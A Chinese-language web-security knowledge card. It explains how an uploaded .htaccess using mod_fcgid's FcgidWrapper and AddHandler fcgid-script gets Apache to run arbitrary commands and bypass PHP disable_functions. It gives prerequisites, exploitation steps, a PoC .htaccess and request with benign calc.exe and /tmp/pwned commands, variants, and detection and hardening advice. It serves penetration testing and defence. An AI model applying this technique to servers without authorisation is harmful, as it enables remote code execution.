---
id: web-php-rce-htaccess-fcgidwrapper-command-execution
title: .htaccess 借 mod_fcgid 的 FcgidWrapper 执行任意命令：Options +ExecCGI + AddHandler fcgid-script 映射扩展名，FcgidWrapper 指向 cmd/脚本
type: scenario
domain: web
path: web/php/rce
technique: htaccess-mod-fcgid-fcgidwrapper-command-execution
tags:
- php
- apache
- htaccess
- fcgid
- fastcgi
- command-execution
- disable-functions-bypass
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V985
  verified_at: '2026-11-21T01:10:36+08:00'
  notes: 已对照原文核对：原文 0x3.5.2 节要求 LoadModule fcgid_module、.htaccess 写 Options +ExecCGI、AddHandler fcgid-script .xx、FcgidWrapper "C:/Windows/System32/cmd.exe /k start calc.exe" .xx，ce.xx 内容随意，访问即触发；卡片 PoC 与原文一致，截图16显示访问 localhost/ce.xx 后计算器弹出，证明命令执行打通；卡片对 disable_functions 不参与执行、Windows/Linux wrapper 差异的说明正确。与 mod_cgi cgi-script+shebang 卡（web-php-rce-htaccess-cgi-addhandler-bypass-disable-functions）机制不同（mod_fcgid FcgidWrapper 无需 shebang），判 new。文章其余场景（SetHandler/AddType 解析、engine 0 源码泄露、auto_prepend/append 包含、pcre 绕过、highlight/docref XSS、error_log 写 Shell、mod_cgi）经抽查均已有 verified 卡覆盖，无需 needs_extraction。原文无版本标记，affected_versions 为空。未在真实目标复测。
url: /docs/web/php/rce/web-php-rce-htaccess-fcgidwrapper-command-execution/
draft: false
kb_aliases:
- FcgidWrapper 命令执行
- mod_fcgid RCE
- .htaccess FastCGI 启动
- AddHandler fcgid-script
- Apache 扩展名映射执行程序
---

## 一句话结论

当 Apache 加载了 `mod_fcgid` 且允许 `.htaccess` 生效时，攻击者可上传一个 `.htaccess`，用 `Options +ExecCGI`、`AddHandler fcgid-script .xx` 把 `.xx` 扩展名映射为 FastCGI 脚本，再用 `FcgidWrapper "<可执行程序> <参数>" .xx` 指定真正要运行的命令；随后访问/上传任意一个 `.xx` 文件（内容随意），mod_fcgid 就会按 wrapper 启动该程序并执行命令——完全不经过 PHP，因此 `disable_functions` 也拦不住（原文以 `cmd.exe /k start calc.exe` 弹计算器验证）。

## 原理

- **FcgidWrapper 的语义**：`mod_fcgid` 用 `FcgidWrapper` 为一类扩展名指定“启动 FastCGI 进程的命令行”。原本用于 `php-cgi` 等解释器，但参数是任意可执行文件+参数；配置生效后，每个匹配扩展名的请求都会由该命令行启动进程处理。
- **两条指令把任意扩展名接上 wrapper**：`AddHandler fcgid-script .xx` 让 Apache 把 `.xx` 交给 `fcgid-script` 处理器；`Options +ExecCGI` 允许该目录执行 CGI/FastCGI。`FcgidWrapper "C:/Windows/System32/cmd.exe /k start calc.exe" .xx` 则把 `.xx` 绑定到这段命令行。
- **为什么能绕过 disable_functions**：命令由 Apache/mod_fcgid 直接 `CreateProcess`/`execve`，PHP 解释器根本不参与；即使 PHP 层禁用了 `system/exec`，也不影响 wrapper 执行。
- **触发面**：不要求上传的文件内容是有效脚本——原文 `ce.xx` 内容随意（含 shebang 行只是形式），访问 `http://target/ce.xx` 即触发；如果目标存在文件上传黑名单绕过/任意文件写入，只要能把 `.htaccess` 与 `.xx` 文件落到同目录即可。
- **平台差异**：Windows 下 wrapper 指向 `cmd.exe /k start ...`；Linux 下可指向 `/bin/bash -c '...'`、`/bin/sh` 或任意自上传的可执行文件/脚本。`FcgidWrapper` 也支持参数引用，具体按 mod_fcgid 版本语法。
- **前置条件**：`LoadModule fcgid_module modules/mod_fcgid.so` 已加载；目录的 `AllowOverride` 允许 `Options`/`FileInfo` 且 `.htaccess` 可被写入/上传。相比 `mod_cgi` 的 `AddHandler cgi-script`，本条走的是 `mod_fcgid` 的 wrapper，不依赖脚本 shebang 解释器。

## 触发条件

- Apache 加载 `mod_fcgid`（`httpd.conf` 中有 `LoadModule fcgid_module modules/mod_fcgid.so`），且目标目录允许 `.htaccess` 覆盖（`AllowOverride All` 或至少包含 `Options FileInfo`）。
- 攻击者可写入/上传 `.htaccess` 到可访问目录，并能放置一个与 AddHandler 扩展名匹配的文件（内容任意）。
- wrapper 指向的可执行文件路径在目标上存在且 Apache 运行账户有执行权限（Windows 的 `cmd.exe`、Linux 的 `/bin/bash` 等）。
- 目标未禁用 `mod_fcgid`/未通过 `FcgidWrapper` 白名单限制；Web 目录可写或存在上传点。

## 利用步骤

1. 确认 Apache 启用了 `mod_fcgid`（错误页/`Server` 头/`phpinfo` 的 loaded modules 或已知配置），并确认 `.htaccess` 生效（上传测试 `.htaccess` 观察行为）。
2. 上传 `.htaccess`：

   ```apache
   Options +ExecCGI
   AddHandler fcgid-script .xx
   FcgidWrapper "C:/Windows/System32/cmd.exe /k start calc.exe" .xx
   ```

   Linux 可用 `FcgidWrapper "/bin/bash -c 'id > /tmp/pwned'" .xx` 一类（按目标 mod_fcgid 参数解析调整）。
3. 上传内容任意的 `ce.xx` 到同目录。
4. 访问 `http://target/<dir>/ce.xx`，mod_fcgid 启动 wrapper 命令行，命令执行。
5. 用无危害命令（写标记文件/弹计算器）验证；授权测试后清理 `.htaccess` 与 `.xx`。

## PoC

`.htaccess`（Windows 演示命令）：

```apache
Options +ExecCGI
AddHandler fcgid-script .xx
FcgidWrapper "C:/Windows/System32/cmd.exe /k start calc.exe" .xx
```

`ce.xx`（内容随意，原文含一行 shebang 形式）：

```text
#!C:/Windows/System32/cmd.exe /k start calc.exe
```

请求：

```http
GET /<upload-dir>/ce.xx HTTP/1.1
Host: target
```

说明：原文在 Windows 本地 Apache + mod_fcgid 环境访问 `localhost/ce.xx` 成功弹出计算器；未在真实目标复跑。Linux 目标需把 wrapper 换成 `/bin/bash` 等并按 mod_fcgid 语法传参。

## 变体与关联

- **同族入口**：`mod_cgi` 的 `AddHandler cgi-script .xx` + shebang 脚本也能执行命令，见 `[[web-php-rce-htaccess-cgi-addhandler-bypass-disable-functions]]`；本卡是 `mod_fcgid` 的 `FcgidWrapper`，不需要脚本本身可执行/有 shebang。
- **变体**：`FcgidWrapper` 可指向任意程序（`powershell.exe -c ...`、`/bin/sh`、自上传二进制）；扩展名可换成任意未被占用的后缀；`AddHandler` 也可用 `SetHandler fcgid-script` 全目录生效（影响面更大）。
- **利用链位置**：常作为“文件上传黑名单未拦 `.htaccess` + 同目录任意文件写入”的后利用步骤；与 `mod_cgi`/SSI 等其它 Apache 解析配置并列，见 `[[web-php-rce-htaccess-ssi-includes-exec]]`。
- **前置探测**：`LoadModule fcgid_module` 可通过 `phpinfo`、Apache 默认错误页、`mod_fcgid` 特有响应头或对 `.htaccess` 指令生效性的差异推断。

## 检测与防御

- **修复**：生产环境禁止上传/写入 `.htaccess`（上传白名单、目录不可写）；不需要时卸载 `mod_fcgid`/`mod_cgi`。
- **配置**：`AllowOverride None`（或最小化 `Options FileInfo`），禁止用户目录级配置；`FcgidWrapper` 只允许管理员在全局配置中设置，禁止 `.htaccess` 覆盖。
- **检测**：Web 目录出现 `.htaccess` 文件；`.htaccess` 中出现 `FcgidWrapper`、`AddHandler fcgid-script`、`Options +ExecCGI` 等指令；Apache 进程派生 `cmd.exe`/`powershell.exe`/`/bin/bash` 等子进程；访问不常见扩展名文件触发进程创建。
- **加固**：Web 进程最小权限、上传目录禁止脚本执行（`RemoveHandler`/`php_admin_flag engine off` 等），并对新建 `.htaccess` 与可执行文件做文件完整性监控。
